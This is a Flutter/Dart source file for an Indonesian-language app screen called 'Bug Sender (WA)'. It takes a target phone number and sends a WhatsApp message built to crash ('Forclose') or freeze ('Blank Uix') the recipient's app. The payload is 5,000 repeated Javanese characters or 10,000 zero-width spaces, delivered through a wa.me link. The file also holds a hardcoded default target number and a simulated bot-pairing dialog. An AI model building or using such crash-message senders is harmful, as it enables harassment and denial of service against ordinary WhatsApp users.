import 'package:flutter/material.dart';
import 'package:url_launcher/url_launcher.dart';

class BugScreen extends StatefulWidget {
  const BugScreen({super.key});

  @override
  State<BugScreen> createState() => _BugScreenState();
}

class _BugScreenState extends State<BugScreen> {
  final TextEditingController _phoneController = TextEditingController(text: '6285716938153');
  String _selectedBug = 'forclose';
  String _selectedSender = '6281234567890';
  List<String> _senders = ['6281234567890', '6289876543210'];

  void _addSender() {
    final controller = TextEditingController();
    showDialog(
      context: context,
      builder: (context) => AlertDialog(
        title: const Text('Tambah Nomor Sender'),
        content: TextField(
          controller: controller,
          keyboardType: TextInputType.phone,
          decoration: const InputDecoration(hintText: 'Contoh: 628xxx'),
        ),
        actions: [
          TextButton(onPressed: () => Navigator.pop(context), child: const Text('Batal')),
          ElevatedButton(
            onPressed: () {
              if (controller.text.isNotEmpty) {
                setState(() {
                  _senders.add(controller.text);
                  _selectedSender = controller.text;
                });
                Navigator.pop(context);
              }
            },
            child: const Text('Simpan'),
          ),
        ],
      ),
    );
  }

  void _showWhatsAppPairingDialog(BuildContext context) {
    final TextEditingController botNumberController = TextEditingController();
    String? pairingCode;
    bool isLoading = false;

    showDialog(
      context: context,
      builder: (context) {
        return StatefulBuilder(
          builder: (context, setState) {
            return AlertDialog(
              title: const Text('Pairing Bot WhatsApp'),
              content: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  const Text('Masukkan nomor WhatsApp bot (contoh: 628xxx)'),
                  const SizedBox(height: 8),
                  TextField(
                    controller: botNumberController,
                    keyboardType: TextInputType.phone,
                    decoration: const InputDecoration(
                      hintText: '628xxx',
                      border: OutlineInputBorder(),
                    ),
                  ),
                  if (pairingCode != null) ...[
                    const SizedBox(height: 16),
                    const Text('Kode Pairing Anda:'),
                    Text(pairingCode!, style: const TextStyle(fontSize: 24, fontWeight: FontWeight.bold, letterSpacing: 4)),
                    const SizedBox(height: 8),
                    const Text('Masukkan kode ini di WhatsApp > Perangkat Tertaut > Tautkan dengan nomor telepon.', textAlign: TextAlign.center, style: TextStyle(fontSize: 10, color: Colors.grey)),
                  ]
                ],
              ),
              actions: [
                TextButton(onPressed: () => Navigator.pop(context), child: const Text('Tutup')),
                if (pairingCode == null)
                  ElevatedButton(
                    onPressed: isLoading ? null : () async {
                      if (botNumberController.text.isEmpty) return;
                      setState(() { isLoading = true; });
                      
                      // Simulasi API call ke server Node.js (Baileys)
                      await Future.delayed(const Duration(seconds: 2));
                      
                      setState(() {
                        isLoading = false;
                        // Kode pairing dummy (di production didapat dari API)
                        pairingCode = 'ABCD-1234'; 
                      });
                    },
                    child: isLoading ? const SizedBox(width: 16, height: 16, child: CircularProgressIndicator(strokeWidth: 2)) : const Text('Dapatkan Kode'),
                  )
              ],
            );
          }
        );
      }
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: const Color(0xFFF4F7FE),
      appBar: AppBar(
        backgroundColor: Colors.transparent,
        elevation: 0,
        title: const Text('Bug Sender (WA)', style: TextStyle(color: Colors.black)),
      ),
      body: SingleChildScrollView(
        padding: const EdgeInsets.all(16),
        child: Column(
          children: [
            Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(16)),
              child: Row(
                children: [
                  const CircleAvatar(backgroundColor: Color(0xFFE8F5E9), child: Icon(Icons.send, color: Colors.green)),
                  const SizedBox(width: 16),
                  Expanded(
                    child: Column(
                      crossAxisAlignment: CrossAxisAlignment.start,
                      children: [
                        const Text('Nomor Pengirim Anda', style: TextStyle(fontWeight: FontWeight.bold)),
                        DropdownButton<String>(
                          value: _selectedSender,
                          isExpanded: true,
                          items: _senders.map((String value) {
                            return DropdownMenuItem<String>(
                              value: value,
                              child: Text(value),
                            );
                          }).toList(),
                          onChanged: (newValue) {
                            setState(() {
                              _selectedSender = newValue!;
                            });
                          },
                        ),
                      ],
                    ),
                  ),
                  IconButton(
                    icon: const Icon(Icons.add_circle, color: Colors.green),
                    onPressed: _addSender,
                  ),
                ],
              ),
            ),
            const SizedBox(height: 16),
            Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(16)),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  const Row(
                    children: [
                      Icon(Icons.phone_android, size: 20),
                      SizedBox(width: 8),
                      Text('Target Number', style: TextStyle(fontWeight: FontWeight.bold)),
                    ],
                  ),
                  const SizedBox(height: 12),
                  TextField(
                    controller: _phoneController,
                    keyboardType: TextInputType.phone,
                    decoration: InputDecoration(
                      prefixIcon: const Icon(Icons.phone, color: Colors.blue),
                      hintText: '628xxx',
                      border: OutlineInputBorder(borderRadius: BorderRadius.circular(12)),
                    ),
                  ),
                ],
              ),
            ),
            const SizedBox(height: 16),
            Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(16)),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  const Row(
                    children: [
                      Icon(Icons.bug_report, size: 20),
                      SizedBox(width: 8),
                      Text('Pilih Tipe Bug', style: TextStyle(fontWeight: FontWeight.bold)),
                    ],
                  ),
                  const SizedBox(height: 12),
                  Row(
                    children: [
                      _buildBugOption('Forclose WA', '#crash', 'forclose'),
                      const SizedBox(width: 12),
                      _buildBugOption('Blank Uix WA', '#freeze', 'blank'),
                    ],
                  )
                ],
              ),
            ),
            const SizedBox(height: 24),
            SizedBox(
              width: double.infinity,
              height: 50,
              child: ElevatedButton.icon(
                style: ElevatedButton.styleFrom(
                  backgroundColor: const Color(0xFF4A7DFF),
                  foregroundColor: Colors.white,
                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(12)),
                ),
                onPressed: () {
                  _sendWaBug();
                },
                icon: const Icon(Icons.send),
                label: const Text('KIRIM BUG KE WA', style: TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
              ),
            ),
            const SizedBox(height: 16),
            SizedBox(
              width: double.infinity,
              height: 50,
              child: ElevatedButton.icon(
                style: ElevatedButton.styleFrom(
                  backgroundColor: Colors.green,
                  foregroundColor: Colors.white,
                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(12)),
                ),
                onPressed: () {
                  _showWhatsAppPairingDialog(context);
                },
                icon: const Icon(Icons.qr_code),
                label: const Text('HUBUNGKAN BOT WA (PAIRING)', style: TextStyle(fontSize: 14, fontWeight: FontWeight.bold)),
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _buildBugOption(String title, String tag, String value) {
    bool isSelected = _selectedBug == value;
    return Expanded(
      child: GestureDetector(
        onTap: () => setState(() => _selectedBug = value),
        child: Container(
          padding: const EdgeInsets.all(16),
          decoration: BoxDecoration(
            color: isSelected ? const Color(0xFF4A7DFF) : const Color(0xFFF4F7FE),
            borderRadius: BorderRadius.circular(16),
          ),
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: [
              Icon(Icons.settings, color: isSelected ? Colors.white : Colors.grey),
              const SizedBox(height: 8),
              Text(title, style: TextStyle(color: isSelected ? Colors.white : Colors.black, fontWeight: FontWeight.bold, fontSize: 12)),
              const SizedBox(height: 4),
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 2),
                decoration: BoxDecoration(
                  color: isSelected ? Colors.white.withOpacity(0.2) : Colors.grey[300],
                  borderRadius: BorderRadius.circular(4),
                ),
                child: Text(tag, style: TextStyle(color: isSelected ? Colors.white : Colors.grey[700], fontSize: 10)),
              )
            ],
          ),
        ),
      ),
    );
  }

  Future<void> _sendWaBug() async {
    String target = _phoneController.text;
    if (target.isEmpty) {
      ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('Target tidak boleh kosong')));
      return;
    }

    String payload = '';
    if (_selectedBug == 'forclose') {
      payload = 'ꦾ' * 5000; 
    } else {
      payload = '\u200B' * 10000;
    }

    final Uri waUri = Uri.parse('https://wa.me/$target?text=$payload');

    try {
      if (!await launchUrl(waUri, mode: LaunchMode.externalApplication)) {
        throw Exception('Tidak bisa membuka WhatsApp');
      }
    } catch (e) {
      ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text('Gagal: $e')));
    }
  }
}
